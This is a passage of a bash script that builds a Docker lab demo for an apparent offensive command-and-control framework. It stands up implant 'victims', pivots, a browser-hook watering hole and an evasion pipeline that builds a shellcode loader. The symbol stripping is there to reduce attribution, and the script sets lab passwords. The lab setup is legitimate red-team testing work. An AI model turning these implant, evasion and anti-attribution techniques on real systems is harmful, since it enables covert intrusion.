#!/usr/bin/env bash
# ──────────────────────────────────────────────────────────────────────────
#  full-live-demo.sh — the "everything on" Raccoon's Den live demo on Docker
#
#  Stands up TWO PSK-ISOLATED meshes (a separate Docker network AND a separate
#  mesh pre-shared key each, so they genuinely cannot see one another), each
#  with its OWN operator + 2-4 victims, and wires up FIVE capabilities so you
#  can exercise them end-to-end:
#
#    1. In-memory VNC-server BOF   — each mesh carries a cgo rascal with a live
#                                    Xvfb desktop; drive it from the browser
#                                    viewer or the `vncbof` REPL command.
#    2. GoWitness (Recon ▸ Screenshots) — gowitness + chromium baked into the
#                                    operator image; the controller shells out
#                                    to them for the Screenshots tab.
#    3. Zig / BOF Designer         — zig (self-contained cross-compiler) baked
#                                    into the operator image → the in-UI BOF
#                                    Designer Compile/Verify path works.
#    6. Ratatoskr overlay          — mesh A is MIXED: alice's anchor runs
#                                    `-transport ovl+tcp` and bridges TCP victims
#                                    and overlay ones into one mesh, drawn as the
#                                    world tree rather than the raccoon. The
#                                    overlay victims come in two groups shown side
#                                    by side: one on the mesh network (an IP path
#                                    exists), one in a segment of its own with no
#                                    route to the mesh at all. Both draw the same,
#                                    because the console reports the connection it
#                                    holds — so the stage MEASURES the difference.
#    5. Capability profiles        — mesh A carries one extra victim built with the
#                                    `minimal` capset (pkg/capset): gated commands
#                                    answer with an honest capability stub, the
#                                    kept ones still work, and `info` reports the
#                                    profile. Verified live over the real mesh.
#    4. Evasion build pipeline     — a HOST-side Evasion build station (the repo
#                                    + nim + mingw-w64 live here, which is where
#                                    `loader/sc` actually builds) drives a real
#                                    shellcode-loader (XLL) build through
#                                    POST /api/evasion/build and verifies the
#                                    artifact + the OPSEC strings gate.
#
#  Mesh A ── operator alice ── fld-a-op (anchor + overlay hub, dual-homed into the
#                              overlay segment) + fld-a-r{1..N} relays + fld-a-vnc
#                              + fld-a-ovl{1..M} (overlay, on the mesh network)
#                              + fld-a-ovlseg{1..K} (overlay, no route to the mesh)
#  Mesh B ── operator bob   ── fld-b-op (anchor) + fld-b-r{1..N} relays + fld-b-vnc
#  (victims per mesh = N relays + 1 VNC target = 2-3, N defaults to 2.)
#
#  It uses its OWN container prefix (fld-), networks (fld-mesh-a / fld-mesh-b)
#  and host ports (8676/8677, evasion 8678), so it COEXISTS with the plain
#  multi-operator / smb demos and NEVER touches the mesh-bridge container.
#
#  Usage:
#     ./scripts/full-live-demo.sh [start|stop|status|keys|add [a|b] [n]|evasion]
#
#  start is DESTRUCTIVE — it tears down every fld-* container and both networks
#  before building. `add` and `evasion` are ADDITIVE and touch nothing that is
#  already running, which is what you want when the answer to "I need one more
#  victim" should not be "lose the lab".
#
#  Env overrides:
#     DOCKER=/opt/homebrew/bin/docker   # bypass a `docker`→`sudo docker` alias
#     RELAYS=2                          # relay-only rascal victims per mesh
#     PORT_A=8676 PORT_B=8677           # host ports for the two operator graph UIs
#     EVASION_PORT=8678                 # host port for the Evasion build station UI
#     EVASION_TTL=86400                 # seconds the station stays up (default 1 day)
#     MIN_NODE=1                        # extra `minimal`-capset victim in mesh A
#     OVL_NODES=2                       # overlay victims ON mesh A's network (0 = off;
#                                       #   the anchor then runs plain TCP)
#     OVL_SEG_NODES=2                   # overlay victims in a network of their own,
#                                       #   with no IP route to the mesh (0 = off)
#     OVL_SEG_CIDR=10.88.7.0/24         # that network's pinned address space
#     OVL_PORT=443                      # the anchor's overlay link listener, in-container
#     DESK_NODE=1                       # xrdp + x11vnc desktop in the isolated segment
#     VNC_NODE=1                        # cgo VNC target per mesh (needs a cgo cross
#                                       #   compiler — aarch64-/x86_64-linux-gnu-gcc
#                                       #   or zig; skipped fail-honest if absent)
#     VNC_GEOMETRY=1280x800x24          # Xvfb geometry on the VNC targets
#     EVASION=1                         # run the host-side Evasion build station
#     CDP_BRIDGE=9333                   # host port for the hooked victim browser's
#                                       #   DevTools endpoint; bumped to the next free
#                                       #   one if taken (a busy port used to kill the
#                                       #   whole hook scenario)
#     SITE_BRIDGE=8080                  # host port for the two lab sites (/news watering
#                                       #   hole, /queue target desk); loopback only, and
#                                       #   0 keeps them container-internal
#     ARCH=amd64|arm64                  # target arch (default: host arch)
#     PSK_A / PSK_B                     # per-mesh PSKs (default: freshly generated)
#     OPA_PUB/OPA_PRIV OPB_PUB/OPB_PRIV # reuse fixed operator keypairs
#     SEED_ENGAGEMENT=demo-nordbruecke  # seed each store (set "" to launch bare)
# ──────────────────────────────────────────────────────────────────────────
set -euo pipefail
# ──────────────────────────────────────────────────────────────────────────
#  pmatch — grep for the END of a pipeline, where `grep -q` is a trap.
#
#  With `set -o pipefail` above, `grep -q` exits on the FIRST match and closes
#  the pipe. An upstream with more to write gets EPIPE, dies on SIGPIPE, and the
#  pipeline returns 141 — so a FOUND match is reported as a FAILURE.
#
#  Measured 2026-11-25 in scripts/test/join-windows-rascal.sh (commit e6866a34):
#  a 163-line body matched on line 13, and the self-check reported the opposite
#  of the truth — green on macOS and red in golang:1.27.4 for the identical
#  input, because whether the upstream finishes before the reader closes is
#  TIMING, not platform. A synthetic 10001-line body returns 141 on both.
#
#  `grep -c` reads to EOF, so nothing closes early, and its exit status carries
#  the same truth: 0 when the count is non-zero, 1 when it is zero. The count
#  itself is discarded. The redirect lives in here so no call site has to place
#  it after a variable argument list.
#
#  Only pipeline-ENDING greps need this. A `grep -q PATTERN file` reads a file,
#  has no upstream to kill, and is left alone on purpose.
# ──────────────────────────────────────────────────────────────────────────
pmatch() { grep -c "$@" >/dev/null; }


DOCKER="${DOCKER:-docker}"
RELAYS="${RELAYS:-2}"
PORT_A="${PORT_A:-8676}"
PORT_B="${PORT_B:-8677}"
EVASION_PORT="${EVASION_PORT:-8678}"
# How long the host-side Evasion station stays up. Was a hardcoded 180s, which
# killed the station three minutes after the demo printed its URL.
EVASION_TTL="${EVASION_TTL:-86400}"
# carol's console (second operator on mesh A).
PORT_C="${PORT_C:-8679}"
VNC_NODE="${VNC_NODE:-1}"
# DESK_NODE adds an xrdp + x11vnc desktop to the ISOLATED segment, so the RDP and
# VNC viewers can be driven against a host with no implant on it, through the
# SMB segment's existing pivot. See demos/rdp-mesh for the standalone version.
DESK_NODE="${DESK_NODE:-1}"
DESK_USER="${DESK_USER:-demo}"
DESK_PASS="${DESK_PASS:-Passw0rd!}"
MIN_NODE="${MIN_NODE:-1}"
# OVL_NODES adds overlay-only victims to mesh A: rascals built with -tags
# meshalt that reach the mesh over the Ratatoskr overlay transport and have NO
# IP path to the operator at all. They peer with alice's anchor, which runs
# -transport ovl+tcp and is therefore the bridge between the two halves.
#
# WHY THE ANCHOR AND NOT A SEPARATE HUB. The console marks a peer as "on the
# overlay" from the addresses of ITS OWN connections, so the trees only appear
# on a console whose node holds the overlay links. Measured on a five-node
# loopback mesh: with a separate bridge container the operator saw five plain
# rascals and one of the overlay victims not at all, because it had no
# connection to them and learnt them only through topology gossip.
OVL_NODES="${OVL_NODES:-2}"
# The anchor's overlay LINK listener, inside the container. Not published to the
# host: the overlay victims are on the same Docker network and dial it by name.
OVL_PORT="${OVL_PORT:-443}"
# OVL_SEG_NODES puts a SECOND pair of overlay victims in a network of their own,
# so the demo shows both halves of the idea side by side:
#
#   fld-a-ovl{1,2}     on mesh A      — reached over the overlay, but an IP path
#                                       to the operator exists and could be used
#   fld-a-ovlseg{1,2}  on OVL_SEG_NET — no IP route to the operator's network at
#                                       all; the overlay is the only way in
#
# The console draws BOTH as world trees, and that is correct rather than a
# shortcoming: it reports the address of the connection it actually holds, and
# in both cases that is an overlay address. The difference is reachability, not
# appearance, so the stage MEASURES it instead of trying to draw it — the same
# shape as the SMB stage, which proves the segment is unreachable rather than
# asserting it.
#
# The anchor gets a second leg on this network so its link listener is reachable
# from there. That is the only crossing point: the victims' default route is the
# segment bridge, they have no route to mesh A's subnet, and a container does not
# forward IP between its legs.
OVL_SEG_NODES="${OVL_SEG_NODES:-2}"
OVL_SEG_NET="${OVL_SEG_NET:-fld-seg-ovl}"
# Pinned for the same reason SEG_CIDR is: an auto-assigned /16 is
# indistinguishable from the mesh networks, and `route probe` has nothing to say
# about it.
OVL_SEG_CIDR="${OVL_SEG_CIDR:-10.88.7.0/24}"
# Capability tags for the `minimal` capset. MUST mirror pkg/capset (the single
# source of truth); pkg/capset's unit tests lock the table, this only has to stay
# in sync with the profile NAME. `minimal` keeps core + bof.
MIN_TAGS="nocap_recon,nocap_lateral,nocap_media,nocap_tap,nocap_relay,nocap_creds,nocap_cloud,nocap_vmloot,nocap_mail,nocap_netintel,nocap_ioring,nocap_privesc"
MIN_CAPS="core,bof"
VNC_GEOMETRY="${VNC_GEOMETRY:-1280x800x24}"
EVASION="${EVASION:-1}"
# INTEL seeds and refreshes the threat-intel corpus inside the alice operator.
# ⚠ A refresh is ~28 outbound HTTPS requests from THIS machine to public feeds,
# attributable to your address — so it is announced loudly and INTEL=0 skips it.
# The mesh demo is otherwise entirely self-contained; this is the one stage that
# talks to the internet.
INTEL="${INTEL:-1}"
# HOOKS runs the browser-hook / watering-hole scenario on top of the stack by
# invoking scripts/browser-hook-demo.sh — the same script, not a copy of it, so
# the two cannot drift. It leaves a hooked Chromium running for the console.
HOOKS="${HOOKS:-1}"
# KITGEN bakes kitgen into the operator image so the Evasion Profile Builder can
# actually BUILD. It is ~100 MB (its own Go toolchain is inside it) and the first
# build downloads that toolchain once, so KITGEN=0 opts out — the builder then
# fails honestly instead of silently doing nothing.
KITGEN="${KITGEN:-1}"
# BOFS exercises the in-memory BOF loader on the cgo VNC rascal: the 64 BusyBOF
# tools, a pipe chain, and the VNC server BOF's reverse connect. Needs VNC_NODE.
BOFS="${BOFS:-1}"
# SMB adds a THIRD network segment with an EXPLICIT CIDR, holding a Samba
# fileserver that is reachable only through a dual-homed pivot rascal. Docker
# auto-assigns /16s, which is why this one is pinned: the segment's address space
# has to be unambiguous for `route probe` to say anything meaningful about it.
SMB="${SMB:-1}"
NET_SEG="${NET_SEG:-fld-seg-smb}"
SEG_CIDR="${SEG_CIDR:-10.77.42.0/24}"
SMB_USER="${SMB_USER:-demo}"
SMB_PASS="${SMB_PASS:-Passw0rd!}"
NET_A="${NET_A:-fld-mesh-a}"
NET_B="${NET_B:-fld-mesh-b}"
IMAGE_REPO="${IMAGE_REPO:-raccoon-fulllive}"
SEED_ENGAGEMENT="${SEED_ENGAGEMENT:-demo-nordbruecke}"
ROOT="$(cd "$(dirname "$0")/.." && pwd)"
DEMO_DIR="$ROOT/bin/full-live-demo"
KEY_ENV="$DEMO_DIR/demo-keys.env"
SIGN_PKG="internal/sync-mesh/pkg/signing"
cd "$ROOT"

# Shared Samba-target recipe (also used by demos/smb-browser/smb-demo.sh) — one
# share layout, one smb.conf, one set of lab credentials for both demos.
# shellcheck source=lib/samba-target.sh
. "$ROOT/scripts/lib/samba-target.sh"

_host_arch="$(uname -m)"
case "${ARCH:-$_host_arch}" in
    x86_64|amd64)  ARCH=amd64 ;;
    aarch64|arm64) ARCH=arm64 ;;
    *) echo "unsupported ARCH '${ARCH:-$_host_arch}' (want amd64|arm64)" >&2; exit 1 ;;
esac
[ "$ARCH" = "arm64" ] && VNC_OS_TOKEN="linux-arm64" || VNC_OS_TOKEN="linux"

C_GRAY='\033[90m'; C_CYAN='\033[36m'; C_GREEN='\033[32m'; C_YELLOW='\033[33m'
C_RED='\033[31m'; C_BOLD='\033[1m'; C_RESET='\033[0m'

banner() {
    echo ""
    echo -e "  ${C_GRAY}╔══════════════════════════════════════════════╗${C_RESET}"
    echo -e "  ${C_GRAY}║  ${C_CYAN}RACCOON'S DEN${C_GRAY}  ·  ${C_YELLOW}Full Live Demo (2 meshes)${C_GRAY}   ║${C_RESET}"
    echo -e "  ${C_GRAY}╚══════════════════════════════════════════════╝${C_RESET}"
    echo ""
}

IMAGE()     { echo "${IMAGE_REPO}:${ARCH}"; }
image_vnc() { echo "${IMAGE_REPO}:vnc-${ARCH}"; }
image_samba(){ echo "${IMAGE_REPO}:samba-${ARCH}"; }
image_desk() { echo "${IMAGE_REPO}:desk-${ARCH}"; }

# pick_free_port <start> — echo the first free host TCP port ≥ <start> (so the demo
# coexists with other demos / ssh forwards instead of failing on a bound port).
pick_free_port() {
    local p="$1" n=0
    while lsof -nP -iTCP:"$p" -sTCP:LISTEN >/dev/null 2>&1 && [ "$n" -lt 100 ]; do
        p=$((p + 1)); n=$((n + 1))
    done
    echo "$p"
}

# ── Resolve the THREE operator keypairs + the two mesh PSKs: env / cache / gen ──
#
# Three operators, two meshes, on purpose:
#   alice + carol  share mesh A  -> the MULTI-OPERATOR plane (sealed chat, presence)
#   bob            owns  mesh B  -> the ISOLATION proof (different PSK, different pnet)
# A single mesh would show collaboration but lose the isolation; two single-operator
# meshes show isolation but no collaboration. This shows both without faking either.
resolve_keypairs() {
    go build -o "$DEMO_DIR/morphkey" ./cmd/morphkey/
    if [ -n "${OPA_PUB:-}" ] && [ -n "${OPA_PRIV:-}" ] && [ -n "${OPB_PUB:-}" ] && [ -n "${OPB_PRIV:-}" ] \
       && [ -n "${OPC_PUB:-}" ] && [ -n "${OPC_PRIV:-}" ]; then
        echo -e "  ${C_GRAY}Using operator keypairs from environment.${C_RESET}"
    else
        echo -e "  ${C_GRAY}[keys] Generating fresh Ed25519 keypairs for alice + bob + carol...${C_RESET}"
        local kpa kpb kpc
        kpa="$("$DEMO_DIR/morphkey" gen)"; kpb="$("$DEMO_DIR/morphkey" gen)"; kpc="$("$DEMO_DIR/morphkey" gen)"
        OPA_PUB="$(echo "$kpa"  | awk '/^PUB/{print $2}')";  OPA_PRIV="$(echo "$kpa" | awk '/^PRIV/{print $2}')"
        OPB_PUB="$(echo "$kpb"  | awk '/^PUB/{print $2}')";  OPB_PRIV="$(echo "$kpb" | awk '/^PRIV/{print $2}')"
        OPC_PUB="$(echo "$kpc"  | awk '/^PUB/{print $2}')";  OPC_PRIV="$(echo "$kpc" | awk '/^PRIV/{print $2}')"
    fi
    OPA_KID="$("$DEMO_DIR/morphkey" kid "$OPA_PUB" | awk '/^KID/{print $2}')"
    OPB_KID="$("$DEMO_DIR/morphkey" kid "$OPB_PUB" | awk '/^KID/{print $2}')"
    OPC_KID="$("$DEMO_DIR/morphkey" kid "$OPC_PUB" | awk '/^KID/{print $2}')"
    # TWO distinct PSKs → two private networks (pnet) → the meshes are isolated.
    PSK_A="${PSK_A:-$("$DEMO_DIR/morphkey" gen | awk '/^PUB/{print $2}' | tr -d '/+=' | cut -c1-32)}"
    PSK_B="${PSK_B:-$("$DEMO_DIR/morphkey" gen | awk '/^PUB/{print $2}' | tr -d '/+=' | cut -c1-32)}"
    [ "$PSK_A" = "$PSK_B" ] && { echo "PSK_A and PSK_B must differ (two isolated meshes)" >&2; exit 1; }

    umask 077
    printf 'OPA_PUB=%s\nOPA_PRIV=%s\nOPB_PUB=%s\nOPB_PRIV=%s\nOPC_PUB=%s\nOPC_PRIV=%s\nPSK_A=%s\nPSK_B=%s\n' \
        "$OPA_PUB" "$OPA_PRIV" "$OPB_PUB" "$OPB_PRIV" "$OPC_PUB" "$OPC_PRIV" "$PSK_A" "$PSK_B" > "$KEY_ENV"
    echo -e "  ${C_GREEN}✓${C_RESET} keypairs + PSKs saved to ${KEY_ENV} (gitignored, chmod 600)"
}

show_keypair() {
    local label="$1" pub="$2" priv="$3"
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🔑 Operator Signing Keypair — ${label}${C_RESET}"
    echo -e "    ${C_GRAY}│${C_RESET} ${C_CYAN}Public  ${C_RESET}(baked into binaries)  ${pub}"
    echo -e "    ${C_GRAY}│${C_RESET} ${C_CYAN}Private ${C_RESET}(operator secret)      ${priv}"
    echo -e "    ${C_GRAY}└ keep the private key safe — anyone holding it can sign + post as ${label}${C_RESET}"
    echo ""
}

# ── Shared operator image: static rascal+controller, BOTH pubkeys + labels baked,
#    plus zig (BOF Designer) + chromium + gowitness (Recon ▸ Screenshots) ──
build_image() {
    local outdir="$DEMO_DIR/$ARCH"; local img; img="$(IMAGE)"
    mkdir -p "$outdir"
    echo -e "  ${C_GRAY}[build] Cross-compiling rascal + controller (linux/${ARCH}) with 2 baked pubkeys + verified labels...${C_RESET}"
    # All THREE pubkeys in every rascal: mesh A's nodes must verify alice AND carol
    # (co-operators), and one image serves both meshes. The PSK is what separates
    # them, not the key list — a bob-signed command cannot even reach mesh A.
    local ld="-s -w -X ${SIGN_PKG}.publicKeyB64=${OPA_PUB},${OPB_PUB},${OPC_PUB} -X ${SIGN_PKG}.operatorLabels=${OPA_KID}:alice,${OPB_KID}:bob,${OPC_KID}:carol"
    CGO_ENABLED=0 GOOS=linux GOARCH="$ARCH" go build -trimpath -ldflags "$ld" -o "$outdir/rascal" ./rascal/
    CGO_ENABLED=0 GOOS=linux GOARCH="$ARCH" go build -trimpath -ldflags "$ld" -o "$outdir/controller" ./controller/
    if [ "$MIN_NODE" = "1" ]; then
        # The SAME source, built with the negative capability tags + the reporting
        # stamp — exactly what `kitgen generate --capset minimal` does.
        echo -e "  ${C_GRAY}[build] Cross-compiling the minimal-capset rascal (-tags ${MIN_TAGS})...${C_RESET}"
        CGO_ENABLED=0 GOOS=linux GOARCH="$ARCH" go build -trimpath -tags "$MIN_TAGS" \
            -ldflags "$ld -X internal/sync-mesh/pkg/buildtag.Profile=minimal -X internal/sync-mesh/pkg/buildtag.Caps=${MIN_CAPS} -X internal/sync-mesh/pkg/buildtag.BuildID=fldminimal01" \
            -o "$outdir/rascal-minimal" ./rascal/
        local _f _m
        _f=$(wc -c <"$outdir/rascal" | tr -d ' '); _m=$(wc -c <"$outdir/rascal-minimal" | tr -d ' ')
        echo -e "  ${C_GREEN}✓${C_RESET} minimal rascal built ${C_GRAY}($((_m/1048576)) MB vs full $((_f/1048576)) MB)${C_RESET}"
    else
        : > "$outdir/rascal-minimal"
    fi
    if [ "${OVL_NODES:-0}" -gt 0 ]; then
        # The overlay transport is behind a build tag: an untagged rascal does
        # not link the overlay library at all and refuses -transport ovl. Same
        # source, same baked keys — only the tag differs.
        echo -e "  ${C_GRAY}[build] Cross-compiling the overlay rascal (-tags meshalt)...${C_RESET}"
        if CGO_ENABLED=0 GOOS=linux GOARCH="$ARCH" go build -trimpath -tags meshalt \
             -ldflags "$ld" -o "$outdir/rascal-ovl" ./rascal/ 2>/tmp/rd-ovl-build.log; then
            echo -e "  ${C_GREEN}✓${C_RESET} overlay rascal built ${C_GRAY}($(( $(wc -c <"$outdir/rascal-ovl") / 1048576 )) MB)${C_RESET}"
        else
            : > "$outdir/rascal-ovl"
            echo -e "  ${C_YELLOW}!${C_RESET} overlay rascal build failed ${C_GRAY}(see /tmp/rd-ovl-build.log) — mesh A stays IP-only${C_RESET}"
            OVL_NODES=0
        fi
    else
        : > "$outdir/rascal-ovl"
    fi
    if [ -n "$SEED_ENGAGEMENT" ]; then
        CGO_ENABLED=0 GOOS=linux GOARCH="$ARCH" go build -trimpath -ldflags "-s -w" -o "$outdir/seeddemo" ./cmd/seeddemo/
    else
        : > "$outdir/seeddemo"
    fi
    # deskprobe: the headless RDP/VNC self-check. Without it the desk stage could
    # only show a URL and claim it works, which is what a screenshot of a black
    # canvas also does.
    if [ "$DESK_NODE" = "1" ]; then
        CGO_ENABLED=0 GOOS=linux GOARCH="$ARCH" go build -trimpath -ldflags "-s -w" -o "$outdir/deskprobe" ./cmd/deskprobe/
    else
        : > "$outdir/deskprobe"
    fi
    # kitgen — the Evasion Profile Builder's build backend. The controller's
    # `host-kitgen` strategy shells out to a kitgen on PATH, so without one in the
    # image the builder's Execute button dies with "kitgen not on PATH and repo root
    # not found" — which is honest but means the whole card is a dead end in the
    # demo. kitgen carries its own embedded Go toolchain, so once it is in the image
    # the operator can build rascals with no network and no repo.
    #
    # It must be built FOR linux/$ARCH, with a linux/$ARCH Go toolchain inside it.
    # `make kitgen HOST_OS=linux HOST_ARCH=$ARCH` does both and caches the tarball;
    # see the kitgen-toolchain target for why the platform stamp matters.
    if [ "$KITGEN" = "1" ]; then
        if [ -s "$outdir/kitgen" ]; then
            echo -e "  ${C_GRAY}[build] Reusing cached kitgen ($(( $(wc -c <"$outdir/kitgen") / 1048576 )) MB).${C_RESET}"
        else
            echo -e "  ${C_GRAY}[build] Building kitgen (linux/${ARCH}, embedded Go toolchain — downloads ~70 MB once)...${C_RESET}"
            if make kitgen HOST_OS=linux HOST_ARCH="$ARCH" >/tmp/rd-kitgen-build.log 2>&1 \
               && [ -s "bin/linux/kitgen" ]; then
                cp "bin/linux/kitgen" "$outdir/kitgen"
                echo -e "  ${C_GREEN}✓${C_RESET} kitgen built ${C_GRAY}($(( $(wc -c <"$outdir/kitgen") / 1048576 )) MB — Evasion Builder can build in-container)${C_RESET}"
            else
                : > "$outdir/kitgen"
                echo -e "  ${C_YELLOW}!${C_RESET} kitgen build failed ${C_GRAY}(see /tmp/rd-kitgen-build.log) — Evasion Builder will fail honestly${C_RESET}"
                KITGEN=0
            fi
        fi
    else
        : > "$outdir/kitgen"
    fi
    # gowitness (SensePost, GPL-3.0, CGO-free v3): NOT vendored — cross-built from
    # upstream, best-effort. Cached across runs. An empty placeholder keeps the COPY
    # happy and makes Screenshots fail honestly ("not on PATH") instead of breaking.
    if [ -s "$outdir/gowitness" ]; then
        echo -e "  ${C_GRAY}[build] Reusing cached gowitness.${C_RESET}"
    else
        echo -e "  ${C_GRAY}[build] Cross-building gowitness (linux/${ARCH}) for Recon ▸ Screenshots...${C_RESET}"
        local gobin; gobin="$(go env GOPATH)/bin"
        if GOOS=linux GOARCH="$ARCH" CGO_ENABLED=0 GOFLAGS=-trimpath \
             go install github.com/sensepost/gowitness@latest >/tmp/rd-gowitness-build.log 2>&1 \
           && { [ -s "$gobin/linux_${ARCH}/gowitness" ] && cp "$gobin/linux_${ARCH}/gowitness" "$outdir/gowitness" \
                || { [ -s "$gobin/gowitness" ] && cp "$gobin/gowitness" "$outdir/gowitness"; }; }; then
            echo -e "  ${C_GREEN}✓${C_RESET} gowitness built"
        else
            : > "$outdir/gowitness"
            echo -e "  ${C_YELLOW}!${C_RESET} gowitness build failed — Screenshots unavailable in-container ${C_GRAY}(see /tmp/rd-gowitness-build.log)${C_RESET}"
        fi
    fi
    echo -e "  ${C_GREEN}✓${C_RESET} ${ARCH} binaries ready"

    cat > "$outdir/Dockerfile" <<'DOCKERFILE'
FROM alpine:3.20
RUN apk add --no-cache ca-certificates socat && \
    (apk add --no-cache zig || echo "[demo-image] zig unavailable — BOF Designer compile disabled in-container")
RUN apk add --no-cache chromium nss freetype harfbuzz ttf-freefont font-noto-emoji \
    || echo "[demo-image] chromium unavailable — Recon Screenshots disabled in-container"
COPY rascal /usr/local/bin/rascal
COPY rascal-minimal /usr/local/bin/rascal-minimal
COPY rascal-ovl /usr/local/bin/rascal-ovl
COPY controller /usr/local/bin/controller
COPY seeddemo /usr/local/bin/seeddemo
COPY gowitness /usr/local/bin/gowitness
COPY kitgen /usr/local/bin/kitgen
COPY deskprobe /usr/local/bin/deskprobe
RUN chmod +x /usr/local/bin/rascal /usr/local/bin/controller && \
    if [ -s /usr/local/bin/rascal-minimal ]; then chmod +x /usr/local/bin/rascal-minimal; else rm -f /usr/local/bin/rascal-minimal; fi && \
    if [ -s /usr/local/bin/rascal-ovl ]; then chmod +x /usr/local/bin/rascal-ovl; else rm -f /usr/local/bin/rascal-ovl; fi && \
    if [ -s /usr/local/bin/seeddemo ]; then chmod +x /usr/local/bin/seeddemo; fi && \
    if [ -s /usr/local/bin/gowitness ]; then chmod +x /usr/local/bin/gowitness; else rm -f /usr/local/bin/gowitness; fi && \
    if [ -s /usr/local/bin/kitgen ]; then chmod +x /usr/local/bin/kitgen; else rm -f /usr/local/bin/kitgen; fi && \
    if [ -s /usr/local/bin/deskprobe ]; then chmod +x /usr/local/bin/deskprobe; else rm -f /usr/local/bin/deskprobe; fi
RUN printf '%s\n' '#!/bin/sh' \
    'for c in /usr/bin/chromium-browser /usr/bin/chromium /usr/lib/chromium/chrome; do' \
    '  [ -x "$c" ] && exec "$c" --no-sandbox --disable-dev-shm-usage --disable-gpu "$@"' \
    'done' \
    'echo "chromium not installed in this image" >&2; exit 127' \
    > /usr/local/bin/chromium-nosandbox && chmod +x /usr/local/bin/chromium-nosandbox
ENV RD_WITNESS_BIN=/usr/local/bin/gowitness \
    RD_WITNESS_CHROME=/usr/local/bin/chromium-nosandbox
ENTRYPOINT ["rascal"]
DOCKERFILE
    echo -e "  ${C_GRAY}[build] Building operator image ${img} (alpine + zig + chromium + gowitness)...${C_RESET}"
    "$DOCKER" build -q --platform "linux/${ARCH}" -t "$img" "$outdir" >/dev/null
    if "$DOCKER" run --rm --entrypoint sh "$img" -c 'command -v zig >/dev/null 2>&1'; then
        echo -e "  ${C_GREEN}✓${C_RESET} image built ${C_GRAY}(zig present → BOF Designer Compile/Verify live)${C_RESET}"
    else
        echo -e "  ${C_GREEN}✓${C_RESET} image built ${C_YELLOW}(zig NOT installed → BOF Designer Compile disabled)${C_RESET}"
    fi
    if "$DOCKER" run --rm --entrypoint sh "$img" -c 'command -v gowitness >/dev/null 2>&1 && { command -v chromium-browser >/dev/null 2>&1 || command -v chromium >/dev/null 2>&1; }'; then
        echo -e "  ${C_GREEN}✓${C_RESET} gowitness + chromium present ${C_GRAY}(Recon ▸ Screenshots live)${C_RESET}"
    else
        echo -e "  ${C_YELLOW}!${C_RESET} gowitness/chromium missing ${C_GRAY}(Screenshots fail-honest)${C_RESET}"
    fi
}

# ── VNC target image: cgo rascal (ELF BOF loader present) + headless Xvfb desktop ──
resolve_vnc_cc() {
    [ -n "${VNC_CC:-}" ] && return 0
    local gnu
    [ "$ARCH" = "arm64" ] && gnu="aarch64-linux-gnu-gcc" || gnu="x86_64-linux-gnu-gcc"
    if command -v "$gnu" >/dev/null 2>&1; then
        VNC_CC="$gnu"
    elif [ "$ARCH" = "amd64" ] && [ "$_host_arch" = "x86_64" ] && command -v gcc >/dev/null 2>&1; then
        VNC_CC="gcc"
    elif command -v zig >/dev/null 2>&1; then
        [ "$ARCH" = "arm64" ] && VNC_CC="zig cc -target aarch64-linux-gnu" \
                              || VNC_CC="zig cc -target x86_64-linux-gnu"
    else
        return 1
    fi
    return 0
}

build_vnc_target_image() {
    local outdir="$DEMO_DIR/vnc-${ARCH}"; local img; img="$(image_vnc)"
    mkdir -p "$outdir"
    if ! resolve_vnc_cc; then
        echo -e "  ${C_YELLOW}[vnc] no cgo cross-compiler for linux/${ARCH} (aarch64-/x86_64-linux-gnu-gcc or zig) — disabling VNC targets.${C_RESET}"
        echo -e "  ${C_GRAY}      The in-memory VNC BOF rides the cgo ELF loader; a static rascal can't load it.${C_RESET}"
        echo -e "  ${C_GRAY}      install one: apt install gcc-aarch64-linux-gnu gcc-x86-64-linux-gnu, or brew install zig.${C_RESET}"
        VNC_NODE=0; return 0
    fi
    echo -e "  ${C_GRAY}[vnc] Cross-compiling cgo rascal (linux/${ARCH}, ELF BOF loader present, CC=${VNC_CC})...${C_RESET}"
    # cgo links through the external linker (zig cc / *-linux-gnu-gcc), which does
    # NOT honour Go's -s -w. -extldflags=-Wl,-s tells that linker to strip the
    # symbol table itself, cutting the attribution-string count ~5500 -> ~2837
    # (the pclntab floor only garble removes). Harmless for gnu-gcc too.
    local ld="-s -w -extldflags=-Wl,-s -X ${SIGN_PKG}.publicKeyB64=${OPA_PUB},${OPB_PUB},${OPC_PUB} -X ${SIGN_PKG}.operatorLabels=${OPA_KID}:alice,${OPB_KID}:bob,${OPC_KID}:carol"
    if ! CGO_ENABLED=1 CC="$VNC_CC" GOOS=linux GOARCH="$ARCH" \
        go build -trimpath -ldflags "$ld" -o "$outdir/rascal" ./rascal/ 2>/dev/null; then
        echo -e "  ${C_YELLOW}[vnc] cgo rascal build failed (toolchain?) — disabling VNC targets.${C_RESET}"
        VNC_NODE=0; return 0
    fi

    cat > "$outdir/Dockerfile" <<'DOCKERFILE'
FROM debian:stable-slim
RUN apt-get update && apt-get install -y --no-install-recommends \
      ca-certificates \
      xvfb x11-apps x11-xserver-utils \
      libx11-6 libxtst6 libxext6 \
    && rm -rf /var/lib/apt/lists/*
COPY rascal /usr/local/bin/rascal
COPY target-entrypoint.sh /usr/local/bin/target-entrypoint.sh
RUN chmod +x /usr/local/bin/rascal /usr/local/bin/target-entrypoint.sh
ENV DISPLAY=:0
ENTRYPOINT ["/usr/local/bin/target-entrypoint.sh"]
DOCKERFILE

    cat > "$outdir/target-entrypoint.sh" <<'ENTRY'
#!/bin/sh
set -e
export DISPLAY=:0
: "${VNC_GEOMETRY:=1280x800x24}"

# RESTART SAFETY. `docker restart` keeps the container filesystem, so the socket
# and lock of the previous X server are still there. The old version of this
# script waited for /tmp/.X11-unix/X0 to EXIST — which was instantly true of the
# stale file — so it marched on while Xvfb was dying with
#   "Fatal server error: Server is already active for display 0"
# Every X client then died too, all four became zombies (the rascal is PID 1 and
# does not reap), and the only symptom an operator ever saw was the VNC BOF
# reporting "XOpenDisplay(NULL) failed — no accessible X display". Measured on a
# restarted fld-a-vnc before this fix.
rm -f /tmp/.X11-unix/X0 /tmp/.X0-lock

Xvfb :0 -screen 0 "$VNC_GEOMETRY" -ac -nolisten tcp >/tmp/xvfb.log 2>&1 &

# And wait for the server to ANSWER, not for a file to appear. xset talks the X
# protocol, so it fails on a stale socket with no server behind it.
i=0
while ! xset -display :0 q >/dev/null 2>&1; do
    i=$((i + 1))
    [ "$i" -ge 100 ] && break
    sleep 0.1
done
if xset -display :0 q >/dev/null 2>&1; then
    echo "[target] X display :0 is up ($VNC_GEOMETRY)"
else
    # Loud, not silent: without this the rascal starts anyway and the VNC BOF
    # fails much later with a message that points at the wrong thing.
    echo "[target] WARNING: X display :0 never answered — the in-memory VNC BOF" >&2
